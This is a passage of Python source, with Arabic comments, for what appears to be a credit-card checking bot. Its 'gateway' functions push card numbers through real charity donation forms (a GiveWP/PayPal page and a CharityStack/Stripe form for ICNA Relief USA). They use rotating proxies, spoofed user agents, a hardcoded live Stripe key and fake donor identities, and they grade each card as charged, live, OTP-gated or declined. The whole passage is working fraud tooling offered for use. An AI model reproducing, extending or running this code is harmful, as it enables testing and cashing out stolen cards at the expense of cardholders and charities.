            'donationFrequency': 'ONE_TIME',
            'coverFees': False,
            'merchantID': 'MU5mMdk2TjweGbRfjrYmDT9k',
            'merchantName': 'ICNA Relief USA',
            'name': name,
            'phone': phone,
            'address': address,
            'address2': '',
            'city': city,
            'tip': 0,
            'region': region,
            'zip': postal_code,
            'country': 'United States',
            'finixSessionKey': finixSessionKey,
            'fund': 'General',
            'subFund': None,
            'formName': 'Give Relief and Restore Dignity',
            'formID': '0c2e534d-f151-46a7-a8b4-4d383e695032',
            'customInputs': [
                {
                    'options': [],
                    'id': 'apjx46n',
                    'title': 'Add a note about your donation',
                    'type': 'LONG_TEXT_INPUT',
                    'required': False,
                    'answers': [],
                    'global': True,
                    'inputType': 'global',
                },
                {
                    'options': ['Yes', 'No'],
                    'id': 'zzi7a2k',
                    'title': 'Do you agree to receive text messages from ICNA Relief related to updates.',
                    'type': 'SINGLE_SELECTION_DROPDOWN',
                    'required': True,
                    'answers': ['No'],
                    'global': True,
                    'inputType': 'global',
                },
            ],
            'elementID': '0c2e534d-f151-46a7-a8b4-4d383e695032',
            'anonymous': False,
            'color': '#f5a623',
            'funds': [],
            'promoCode': '',
            'salesforceCampaignID': '7011C000000Fw36QAC',
            'schedulePayment': {
                'ONE_TIME_General_1_Give Relief and Restore Dignity': {
                    'amount': amount,
                    'fund': 'General',
                    'frequency': 'ONE_TIME',
                    'fundraiser': 'Give Relief and Restore Dignity',
                    'quantity': 1,
                    'timePicker': 'one-time',
                    'showComponent': False,
                    'aggregate': None,
                    'timeValue': None,
                },
            },
            'timezone': 'Africa/Cairo',
            'formUserTimezone': None,
            'products': [],
            'thing': thing,
            'utmTags': {'utmSource': '', 'utmMedium': '', 'utmCampaign': '', 'utmContent': '', 'utmTerm': ''},
            'mappedData': {},
            'captchaToken': None,
            'dedicationType': '',
            'dedicationName': '',
            'dedicationMessage': '',
        }

        current_ip = get_current_proxy_ip()

        try:
            response = make_direct_request(
                'POST',
                'https://w5vx3lwxhb.execute-api.us-east-2.amazonaws.com/checkout/card',
                max_retries=3,
                headers=headers_charity,
                json=json_data,
                timeout=30
            )

            response_text = response.text
            response_lower = response_text.lower()

            # محاولة تحليل JSON
            try:
                response_json = response.json()

                # التحقق من نجاح العملية (CHARGE)
                if response_json.get('success') or response_json.get('status') == 'succeeded':
                    if 'stripechargeid' in response_lower or 'stripeintentid' in response_lower:
                        return {
                            'status': 'approved',
                            'message': 'CHARGE 5$ 💸',
                            'result_type': 'CHARGE',
                            'card_info': card_info,
                            'proxy_ip': current_ip
                        }

                # التحقق من OTP
                if response_json.get('requires_action') or response_json.get('next_action') == 'use_stripe_sdk':
                    return {
                        'status': 'approved',
                        'message': 'OTP Required',
                        'result_type': 'OTP',
                        'card_info': card_info,
                        'proxy_ip': current_ip
                    }

                # التحقق من Payment Declined مع transactionId (INSUFFICIENT FUNDS)
                if response_json.get('message') == 'Payment Declined. Try another method.' and response_json.get('state') == 'FAILED':
                    if 'transactionid' in response_lower:
                        return {
                            'status': 'approved',
                            'message': 'Insufficient Funds',
                            'result_type': 'INSUFFICIENT_FUNDS',
                            'card_info': card_info,
                            'proxy_ip': current_ip
                        }
                    else:
                        return {
                            'status': 'approved',
                            'message': 'Insufficient Funds',
                            'result_type': 'INSUFFICIENT_FUNDS',
                            'card_info': card_info,
                            'proxy_ip': current_ip
                        }

                # التحقق من أخطاء محددة
                if response_json.get('error'):
                    error_msg = response_json['error'].get('message', '').lower() if isinstance(response_json['error'], dict) else str(response_json['error']).lower()
                    if 'insufficient funds' in error_msg:
                        return {
                            'status': 'approved',
                            'message': 'Insufficient Funds',
                            'result_type': 'INSUFFICIENT_FUNDS',
                            'card_info': card_info,
                            'proxy_ip': current_ip
                        }
                    elif 'security code' in error_msg or 'cvc' in error_msg:
                        return {
                            'status': 'approved',
                            'message': 'CCN - Security Code Error',
                            'result_type': 'CCN',
                            'card_info': card_info,
                            'proxy_ip': current_ip
                        }
                    elif 'expired' in error_msg:
                        return {
                            'status': 'approved',
                            'message': 'EXPIRED CARD',
                            'result_type': 'EXPIRED',
                            'card_info': card_info,
                            'proxy_ip': current_ip
                        }

            except Exception:
                pass  # ليس JSON صالح

            # تحليل نصي احتياطي
            if 'your card number is incorrect' in response_lower:
                return {
                    'status': 'declined',
                    'message': 'Your card number is incorrect',
                    'result_type': 'DECLINED',
                    'card_info': card_info,
                    'proxy_ip': current_ip
                }

            if 'your card was declined' in response_lower:
                return {
                    'status': 'declined',
                    'message': 'Your card was declined',
                    'result_type': 'DECLINED',
                    'card_info': card_info,
                    'proxy_ip': current_ip
                }

            if 'requires_action' in response_lower or '3d_secure' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'OTP Required',
                    'result_type': 'OTP',
                    'card_info': card_info,
                    'proxy_ip': current_ip
                }

            if 'stripechargeid' in response_lower or 'stripeintentid' in response_lower:
                if 'success' in response_lower or 'succeeded' in response_lower:
                    return {
                        'status': 'approved',
                        'message': 'CHARGE 5$ 💸',
                        'result_type': 'CHARGE',
                        'card_info': card_info,
                        'proxy_ip': current_ip
                    }

            if 'payment declined' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'Insufficient Funds',
                    'result_type': 'INSUFFICIENT_FUNDS',
                    'card_info': card_info,
                    'proxy_ip': current_ip
                }

            if 'insufficient funds' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'Insufficient Funds',
                    'result_type': 'INSUFFICIENT_FUNDS',
                    'card_info': card_info,
                    'proxy_ip': current_ip
                }

            if 'security code' in response_lower or ('cvc' in response_lower and 'incorrect' in response_lower):
                return {
                    'status': 'approved',
                    'message': 'CCN - Security Code Error',
                    'result_type': 'CCN',
                    'card_info': card_info,
                    'proxy_ip': current_ip
                }

            if 'expired' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'EXPIRED CARD',
                    'result_type': 'EXPIRED',
                    'card_info': card_info,
                    'proxy_ip': current_ip
                }

            if 'success' in response_lower or 'succeeded' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'CHARGE 5$ 💸',
                    'result_type': 'CHARGE',
                    'card_info': card_info,
                    'proxy_ip': current_ip
                }

            # إذا لم يتم التعرف على أي رد
            return {
                'status': 'declined',
                'message': 'Transaction Declined',
                'result_type': 'DECLINED',
                'card_info': card_info,
                'proxy_ip': current_ip
            }

        except Exception as e:
            logging.error(f"[mejor] CharityStack request failed: {e}")
            return {
                'status': 'error',
                'message': f'CharityStack request failed: {str(e)}',
                'result_type': 'ERROR',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

    except Exception as e:
        logging.error(f"[mejor] Error: {e}")
        return {
            'status': 'error',
            'message': f"Error: {str(e)}",
            'result_type': 'ERROR',
            'card_info': card_info if 'card_info' in locals() else {},
            'proxy_ip': get_current_proxy_ip()
        }

def Tele(card_details_string):
    """mejor gateway - renamed for compatibility"""
    return mejor(card_details_string)

def Destiny(card_details_string):
    """mejor gateway - renamed for compatibility"""
    return mejor(card_details_string)

# ==================== دالة تحليل الردود الموحدة (للبوابات القديمة فقط) ====================
def parse_paypal_response(text, card_info, proxy_ip=None):
    """
    تحليل النص النهائي لبوابات PayPal (للبوابات القديمة فقط)
    """
    text_upper = text.upper()
    text_lower = text.lower()
    
    result = {
        'card_info': card_info,
        'proxy_ip': proxy_ip if proxy_ip else get_current_proxy_ip()
    }
    
    # DO_NOT_HONOR
    if 'DO_NOT_HONOR' in text_upper:
        return {**result, 'status': 'declined', 'message': 'Do not honor', 'result_type': 'DECLINED'}
    
    # INSUFFICIENT_FUNDS
    if 'INSUFFICIENT_FUNDS' in text_upper:
        return {**result, 'status': 'approved', 'message': 'Insufficient Funds', 'result_type': 'INSUFFICIENT_FUNDS'}
    
    # CVV2_FAILURE
    if 'CVV2_FAILURE' in text_upper:
        return {**result, 'status': 'approved', 'message': 'CVV2_FAILURE - CCN', 'result_type': 'CCN'}
    
    # EXPIRED_CARD
    if 'EXPIRED_CARD' in text_upper:
        return {**result, 'status': 'approved', 'message': 'EXPIRED_CARD', 'result_type': 'EXPIRED'}
    
    # LOST_OR_STOLEN
    if 'LOST_OR_STOLEN' in text_upper:
        return {**result, 'status': 'declined', 'message': 'LOST OR STOLEN', 'result_type': 'DECLINED'}
    
    # INVALID_ACCOUNT
    if 'INVALID_ACCOUNT' in text_upper:
        return {**result, 'status': 'declined', 'message': 'INVALID_ACCOUNT', 'result_type': 'DECLINED'}
    
    # ACCOUNT_CLOSED
    if 'ACCOUNT_CLOSED' in text_upper or 'PAYER_ACCOUNT_LOCKED_OR_CLOSED' in text_upper:
        return {**result, 'status': 'declined', 'message': 'Account closed', 'result_type': 'DECLINED'}
    
    # SUSPECTED_FRAUD
    if 'SUSPECTED_FRAUD' in text_upper:
        return {**result, 'status': 'declined', 'message': 'SUSPECTED_FRAUD', 'result_type': 'DECLINED'}
    
    # REATTEMPT_NOT_PERMITTED
    if 'REATTEMPT_NOT_PERMITTED' in text_upper:
        return {**result, 'status': 'declined', 'message': 'REATTEMPT NOT PERMITTED', 'result_type': 'DECLINED'}
    
    # ORDER_NOT_APPROVED
    if 'ORDER_NOT_APPROVED' in text_upper:
        return {**result, 'status': 'declined', 'message': 'ORDER_NOT_APPROVED', 'result_type': 'DECLINED'}
    
    # PICKUP_CARD_SPECIAL_CONDITIONS
    if 'PICKUP_CARD_SPECIAL_CONDITIONS' in text_upper:
        return {**result, 'status': 'declined', 'message': 'PICKUP_CARD_SPECIAL_CONDITIONS', 'result_type': 'DECLINED'}
    
    # PAYER_CANNOT_PAY
    if 'PAYER_CANNOT_PAY' in text_upper:
        return {**result, 'status': 'declined', 'message': 'PAYER CANNOT PAY', 'result_type': 'DECLINED'}
    
    # GENERIC_DECLINE
    if 'GENERIC_DECLINE' in text_upper:
        return {**result, 'status': 'declined', 'message': 'GENERIC_DECLINE', 'result_type': 'DECLINED'}
    
    # COMPLIANCE_VIOLATION
    if 'COMPLIANCE_VIOLATION' in text_upper:
        return {**result, 'status': 'declined', 'message': 'COMPLIANCE VIOLATION', 'result_type': 'DECLINED'}
    
    # TRANSACTION NOT PERMITTED
    if 'TRANSACTION NOT PERMITTED' in text_upper:
        return {**result, 'status': 'declined', 'message': 'TRANSACTION NOT PERMITTED', 'result_type': 'DECLINED'}
    
    # PAYMENT_DENIED
    if 'PAYMENT_DENIED' in text_upper:
        return {**result, 'status': 'declined', 'message': 'PAYMENT_DENIED', 'result_type': 'DECLINED'}
    
    # INVALID_TRANSACTION
    if 'INVALID_TRANSACTION' in text_upper:
        return {**result, 'status': 'declined', 'message': 'INVALID TRANSACTION', 'result_type': 'DECLINED'}
    
    # RESTRICTED_OR_INACTIVE_ACCOUNT
    if 'RESTRICTED_OR_INACTIVE_ACCOUNT' in text_upper:
        return {**result, 'status': 'declined', 'message': 'RESTRICTED OR INACTIVE ACCOUNT', 'result_type': 'DECLINED'}
    
    # SECURITY_VIOLATION
    if 'SECURITY_VIOLATION' in text_upper:
        return {**result, 'status': 'declined', 'message': 'SECURITY_VIOLATION', 'result_type': 'DECLINED'}
    
    # DECLINED_DUE_TO_UPDATED_ACCOUNT
    if 'DECLINED_DUE_TO_UPDATED_ACCOUNT' in text_upper:
        return {**result, 'status': 'declined', 'message': 'DECLINED DUE TO UPDATED ACCOUNT', 'result_type': 'DECLINED'}
    
    # INVALID_OR_RESTRICTED_CARD
    if 'INVALID_OR_RESTRICTED_CARD' in text_upper:
        return {**result, 'status': 'declined', 'message': 'INVALID CARD', 'result_type': 'DECLINED'}
    
    # CRYPTOGRAPHIC_FAILURE
    if 'CRYPTOGRAPHIC_FAILURE' in text_upper:
        return {**result, 'status': 'declined', 'message': 'CRYPTOGRAPHIC FAILURE', 'result_type': 'DECLINED'}
    
    # DECLINED_PLEASE_RETRY
    if 'DECLINED_PLEASE_RETRY' in text_upper:
        return {**result, 'status': 'declined', 'message': 'DECLINED PLEASE RETRY LATER', 'result_type': 'DECLINED'}
    
    # TX_ATTEMPTS_EXCEED_LIMIT
    if 'TX_ATTEMPTS_EXCEED_LIMIT' in text_upper:
        return {**result, 'status': 'declined', 'message': 'EXCEED LIMIT', 'result_type': 'DECLINED'}
    
    # success أو approved في JSON
    if 'success' in text_lower or '"status":"COMPLETED"' in text or '"status":"APPROVED"' in text:
        if not any(x in text_upper for x in ['ERROR', 'DECLINE', 'FAILED']):
            return {**result, 'status': 'approved', 'message': 'Charge !', 'result_type': 'CHARGE'}
        else:
            return {**result, 'status': 'error', 'message': 'UNKNOWN_ERROR', 'result_type': 'ERROR'}
    elif '"success":true' in text_lower or '"approved":true' in text_lower:
        if not any(x in text_upper for x in ['ERROR', 'DECLINE', 'FAILED']):
            return {**result, 'status': 'approved', 'message': 'Charge !', 'result_type': 'CHARGE'}
        else:
            return {**result, 'status': 'error', 'message': 'UNKNOWN_ERROR', 'result_type': 'ERROR'}
    else:
        try:
            resp_json = json.loads(text)
            if 'data' in resp_json and 'error' in resp_json['data']:
                return {**result, 'status': 'declined', 'message': resp_json['data']['error'], 'result_type': 'DECLINED'}
            elif 'message' in resp_json:
                return {**result, 'status': 'declined', 'message': resp_json['message'], 'result_type': 'DECLINED'}
        except:
            pass
        
        if len(text) < 100 and not any(x in text_upper for x in ['SUCCESS', 'COMPLETED', 'APPROVED']):
            return {**result, 'status': 'declined', 'message': text.strip(), 'result_type': 'DECLINED'}
        
        return {**result, 'status': 'error', 'message': 'UNKNOWN_ERROR', 'result_type': 'ERROR'}

# ==================== بوابة mejor Charge (الأصلية) مع البروكسي ====================
def mejorCharge(card_details_string):
    """
    mejor Charge Gateway – PayPal 0.1$ Donation
    مع استخدام البروكسي
    """
    try:
        parts = card_details_string.strip().split('|')
        if len(parts) != 4:
            return {
                'status': 'error',
                'message': 'Invalid card format. Expected NUMBER|MONTH|YEAR|CVC',
                'result_type': 'ERROR',
                'card_info': {}
            }

        card_number = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip()

        # التحقق من BIN المحظور قبل أي شيء
        bin_number = card_number[:6]
        bin_info = get_cached_bin_info(card_number)
        card_info = {
            'scheme': bin_info['brand'],
            'type': bin_info['type'],
            'prepaid': 'N/A',
            'country_code_2_char': bin_info.get('country_code', ''),
            'country_full_name': bin_info['country_name'],
            'country_flag': bin_info['country_flag'],
            'bank_name': bin_info['bank'],
            'level': bin_info['level'],
            'bin_format': bin_info['bin_format']
        }
        
        if is_bin_blocked(bin_number):
            return {
                'status': 'declined',
                'message': 'BIN is blocked',
                'result_type': 'BLOCKED',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        if len(year) == 2:
            year_full = f"20{year}"
            year_short = year
        elif len(year) == 4:
            year_full = year
            year_short = year[2:]
        else:
            return {'status': 'error', 'message': 'Invalid year', 'result_type': 'ERROR', 'card_info': card_info}

        # الحصول على بروكسي من الملف
        proxy_str = get_available_proxy()
        proxy_display = get_proxy_display_name(proxy_str) if proxy_str else DIRECT_CONNECTION_LABEL
        
        # إنشاء جلسة مع البروكسي
        try:
            session = create_session_with_proxy(proxy_str)
            user = user_agent_generator.get_random_user_agent()
            headers = {'user-agent': user}
            response = session.get(
                'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/',
                headers=headers,
                timeout=30
            )
        except Exception as e:
            if proxy_str: release_proxy(proxy_str)
            proxy_str = None
            proxy_display = DIRECT_CONNECTION_LABEL
            session = create_session_with_proxy(None)
            response = session.get(
                'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/',
                headers={'user-agent': user_agent_generator.get_random_user_agent()},
                timeout=30
            )
        except:
            return {'status': 'error', 'message': 'SITE_CONNECTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        try:
            id_form1 = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text)
            id_form2 = re.search(r'name="give-form-id" value="(.*?)"', response.text)
            nonec = re.search(r'name="give-form-hash" value="(.*?)"', response.text)
            enc = re.search(r'"data-client-token":"(.*?)"', response.text)
            
            if not all([id_form1, id_form2, nonec, enc]):
                return {'status': 'error', 'message': 'EXTRACTION_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
                
            id_form1 = id_form1.group(1)
            id_form2 = id_form2.group(1)
            nonec = nonec.group(1)
            
            dec = base64.b64decode(enc.group(1)).decode('utf-8')
            au = re.search(r'"accessToken":"(.*?)"', dec)
            if not au:
                return {'status': 'error', 'message': 'TOKEN_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
            au = au.group(1)
        except:
            return {'status': 'error', 'message': 'EXTRACTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        headers = {
            'origin': 'https://bacarotourvenezia.com',
            'referer': 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': id_form1,
            'give-form-id': id_form2,
            'give-form-title': '',
            'give-current-url': 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/',
            'give-form-url': 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/',
            'give-form-minimum': '0.01',
            'give-form-maximum': '999999.99',
            'give-form-hash': nonec,
            'give-price-id': '3',
            'give-recurring-logged-in-only': '',
            'give-logged-in-only': '1',
            '_give_is_donation_recurring': '0',
            'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
            'give-amount': '0.50',
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': 'DRGAM',
            'give_last': 'rights and',
            'give_email': 'drgam22@gmail.com',
            'card_name': 'drgam ',
            'card_exp_month': '',
            'card_exp_year': '',
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        
        try:
            session.post(
                'https://www.bacarotourvenezia.com/wp-admin/admin-ajax.php',
                headers=headers,
                data=data,
                timeout=30
            )
        except:
            pass

        data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/'),
            'give-form-url': (None, 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/'),
            'give-form-minimum': (None, '0.01'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '0.50'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': data.content_type,
            'origin': 'https://bacarotourvenezia.com',
            'referer': 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://www.bacarotourvenezia.com/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_create_order'},
                headers=headers,
                data=data,
                timeout=30
            )
            
            if response.status_code != 200:
                return {'status': 'error', 'message': 'ORDER_CREATE_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
                
            resp_json = response.json()
            if 'data' not in resp_json or 'id' not in resp_json['data']:
                return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}
                
            tok = resp_json['data']['id']
            
            try:
                headers_paypal = {
                    'authority': 'api.paypal.com',
                    'accept': 'application/json',
                    'authorization': f'Bearer {au}',
                    'content-type': 'application/json',
                    'origin': 'https://www.bacarotourvenezia.com',
                    'referer': 'https://www.bacarotourvenezia.com/',
                    'user-agent': user,
                }

                json_confirm = {
                    'payment_source': {
                        'card': {
                            'number': card_number,
                            'expiry': f'20{year_short}-{month}',
                            'security_code': cvv,
                            'name': 'DRGAM User',
                            'attributes': {
                                'verification': {
                                    'method': 'SCA_WHEN_REQUIRED',
                                }
                            }
                        }
                    }
                }

                confirm_response = session.post(
                    f'https://api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source',
                    headers=headers_paypal,
                    json=json_confirm,
                    timeout=30
                )
                
                if confirm_response.status_code == 200:
                    confirm_json = confirm_response.json()
                    if confirm_json.get('status') == 'PAYER_ACTION_REQUIRED':
                        for link in confirm_json.get('links', []):
                            if link.get('rel') == 'payer-action':
                                try:
                                    session.get(link['href'], headers={'user-agent': user}, timeout=30)
                                except:
                                    pass
                                break
            except:
                pass
                    
        except:
            return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/'),
            'give-form-url': (None, 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/'),
            'give-form-minimum': (None, '0.01'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '0.50'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': data.content_type,
            'origin': 'https://bacarotourvenezia.com',
            'referer': 'https://www.bacarotourvenezia.com/en/donations/bacarotour-2/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://www.bacarotourvenezia.com/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_approve_order', 'order': tok},
                headers=headers,
                data=data,
                timeout=30
            )
        except:
            if proxy_str: release_proxy(proxy_str)
            return {'status': 'error', 'message': 'FINAL_REQUEST_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}

        if proxy_str: release_proxy(proxy_str)
        return parse_paypal_response(response.text, card_info, proxy_display)
            
    except Exception as e:
        return {
            'status': 'error',
            'message': f"ERROR: {str(e)}",
            'result_type': 'ERROR',
            'card_info': {},
            'proxy_ip': get_current_proxy_ip()
        }

# ==================== بوابة mejor CHARGE 5$ (CharityStack) - مع القيم المحدثة تلقائياً ====================
def mejorCharge1(card_details_string, stop_checker=None):
    """
    mejor Charge 5$  – CharityStack Donation
    ردودها خاصة بها: CHARGE, INSUFFICIENT_FUNDS, CCN, OTP, EXPIRED, DECLINED
    بدون CVV
    مع تحديث تلقائي للقيم
    """
    try:
        parts = card_details_string.strip().split('|')
        if len(parts) != 4:
            return {
                'status': 'error',
                'message': 'Invalid card format. Expected NUMBER|MONTH|YEAR|CVC',
                'result_type': 'ERROR',
                'card_info': {}
            }

        card_number = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip()

        # التحقق من BIN المحظور قبل أي شيء
        bin_number = card_number[:6]
        bin_info = get_cached_bin_info(card_number)
        card_info = {
            'scheme': bin_info['brand'],
            'type': bin_info['type'],
            'prepaid': 'N/A',
            'country_code_2_char': bin_info.get('country_code', ''),
            'country_full_name': bin_info['country_name'],
            'country_flag': bin_info['country_flag'],
            'bank_name': bin_info['bank'],
            'level': bin_info['level'],
            'bin_format': bin_info['bin_format']
        }
        
        if is_bin_blocked(bin_number):
            return {
                'status': 'declined',
                'message': 'BIN is blocked',
                'result_type': 'BLOCKED',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        # معالجة السنة
        if len(year) == 2:
            year_full = f"20{year}"
            year_short = year
        elif len(year) == 4:
            year_full = year
            year_short = year[2:]
        else:
            return {'status': 'error', 'message': 'Invalid year', 'result_type': 'ERROR', 'card_info': card_info}

        session = create_session_with_proxy()
        user = user_agent_generator.get_random_user_agent()

        # بيانات ثابتة
        postal_code = '10080'
        name = 'Mo mejor'
        email = 'm.mejor2210@gmail.com'
        phone = '+12053718347'
        address = 'New York city'
        city = 'New York'
        region = 'New York'
        amount = 5
        
        # استخدام القيم المحدثة تلقائياً
        finixSessionKey = CHARITY_FINIX_SESSION_KEY
        thing = CHARITY_THING_VALUE
        stripe_customer_id = CHARITY_STRIPE_CUSTOMER_ID

        # --- 1. إنشاء Payment Method مع Stripe ---
        headers_stripe = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': user,
        }

        guid = str(uuid.uuid4())
        muid = str(uuid.uuid4())
        sid = str(uuid.uuid4())
        time_on_page = random.randint(10000, 90000)
        client_session_id = str(uuid.uuid4())

        data_stripe = f'''type=card&billing_details[address][postal_code]={postal_code}&card[number]={card_number}&card[cvc]={cvv}&card[exp_month]={month}&card[exp_year]={year_short}&guid={guid}&muid={muid}&sid={sid}&payment_user_agent=stripe.js%2Fceeb51e570%3B+stripe-js-v3%2Fceeb51e570%3B+split-card-element&referrer=https%3A%2F%2Fwww.charitystack.com&time_on_page={time_on_page}&client_attribution_metadata[client_session_id]={client_session_id}&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=split-card-element&client_attribution_metadata[merchant_integration_version]=2017&key=pk_live_51Lb9EUFFzBBowpWlE2Xs4YOVtWnwtnKn922MCAT9Mu1uKZFf5hCKh65fSgotTolYZ0nCD9Ld2qwhKO3fodg60cW200o0jfz0Ga&_stripe_account=acct_1QHq9DFMgHnHt7ec&_stripe_version=2025-09-30.clover'''

        stripe_pm_id = None
        for attempt in range(2):
            try:
                response_stripe = session.post('https://api.stripe.com/v1/payment_methods',
                                               headers=headers_stripe, data=data_stripe, timeout=25)
                if response_stripe.status_code == 200:
                    stripe_json = response_stripe.json()
                    if 'id' in stripe_json:
                        stripe_pm_id = stripe_json['id']
                        break
                time.sleep(1)
            except Exception as e:
                logging.error(f"Stripe attempt {attempt+1} failed: {e}")
                continue

        if not stripe_pm_id:
            return {
                'status': 'error',
                'message': 'Failed to create Stripe payment method',
                'result_type': 'ERROR',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        time.sleep(random.uniform(1, 2))

        # --- 2. إرسال الدفع إلى CharityStack ---
        headers_charity = {
            'authority': 'w5vx3lwxhb.execute-api.us-east-2.amazonaws.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/json',
            'origin': 'https://www.charitystack.com',
            'referer': 'https://www.charitystack.com/',
            'user-agent': user,
        }

        new_uuid = str(uuid.uuid4())

        json_data = {
            'paymentProcessor': 'STRIPE',
            'stripeAccountID': 'acct_1QHq9DFMgHnHt7ec',
            'customerID': stripe_customer_id,  # التغيير: من stripeCustomerID إلى customerID
            'paymentMethod': {
                'id': stripe_pm_id,
                'object': 'payment_method',
                'allow_redisplay': 'unspecified',
                'billing_details': {
                    'address': {
                        'city': None,
                        'country': None,
                        'line1': None,
                        'line2': None,
                        'postal_code': postal_code,
                        'state': None,
                    },
                    'email': None,
                    'name': None,
                    'phone': None,
                    'tax_id': None,
                },
                'card': {
                    'brand': 'visa',
                    'checks': {
                        'address_line1_check': None,
                        'address_postal_code_check': None,
                        'cvc_check': None,
                    },
                    'country': 'US',
                    'display_brand': 'visa',
                    'exp_month': int(month),
                    'exp_year': int(year_full),
                    'funding': 'credit',
                    'generated_from': None,
                    'last4': card_number[-4:],
                    'networks': {
                        'available': ['visa'],
                        'preferred': None,
                    },
                    'regulated_status': 'regulated',
                    'three_d_secure_usage': {'supported': True},
                    'wallet': None,
                },
                'created': 1772986688,
                'customer': None,
                'customer_account': None,
                'livemode': True,
                'radar_options': {},
                'type': 'card',
            },
            'amount': amount,
            'email': email,
            'orgName': '',
            'uuid': new_uuid,
            'donationFrequency': 'ONE_TIME',
            'coverFees': False,
            'merchantID': 'MU5mMdk2TjweGbRfjrYmDT9k',
            'merchantName': 'ICNA Relief USA',
            'name': name,
            'phone': phone,
            'address': address,
            'address2': '',
            'city': city,
            'tip': 0,
            'region': region,
            'zip': postal_code,
            'country': 'United States',
            'finixSessionKey': finixSessionKey,  # قيمة محدثة تلقائياً
            'fund': 'General',
            'subFund': None,
            'formName': 'Give Relief and Restore Dignity',
            'formID': '0c2e534d-f151-46a7-a8b4-4d383e695032',
            'customInputs': [
                {
                    'options': [],
                    'id': 'apjx46n',
                    'title': 'Add a note about your donation',
                    'type': 'LONG_TEXT_INPUT',
                    'required': False,
                    'answers': [],
                    'global': True,
                    'inputType': 'global',
                },
                {
                    'options': ['Yes', 'No'],
                    'id': 'zzi7a2k',
                    'title': 'Do you agree to receive text messages from ICNA Relief related to updates.',
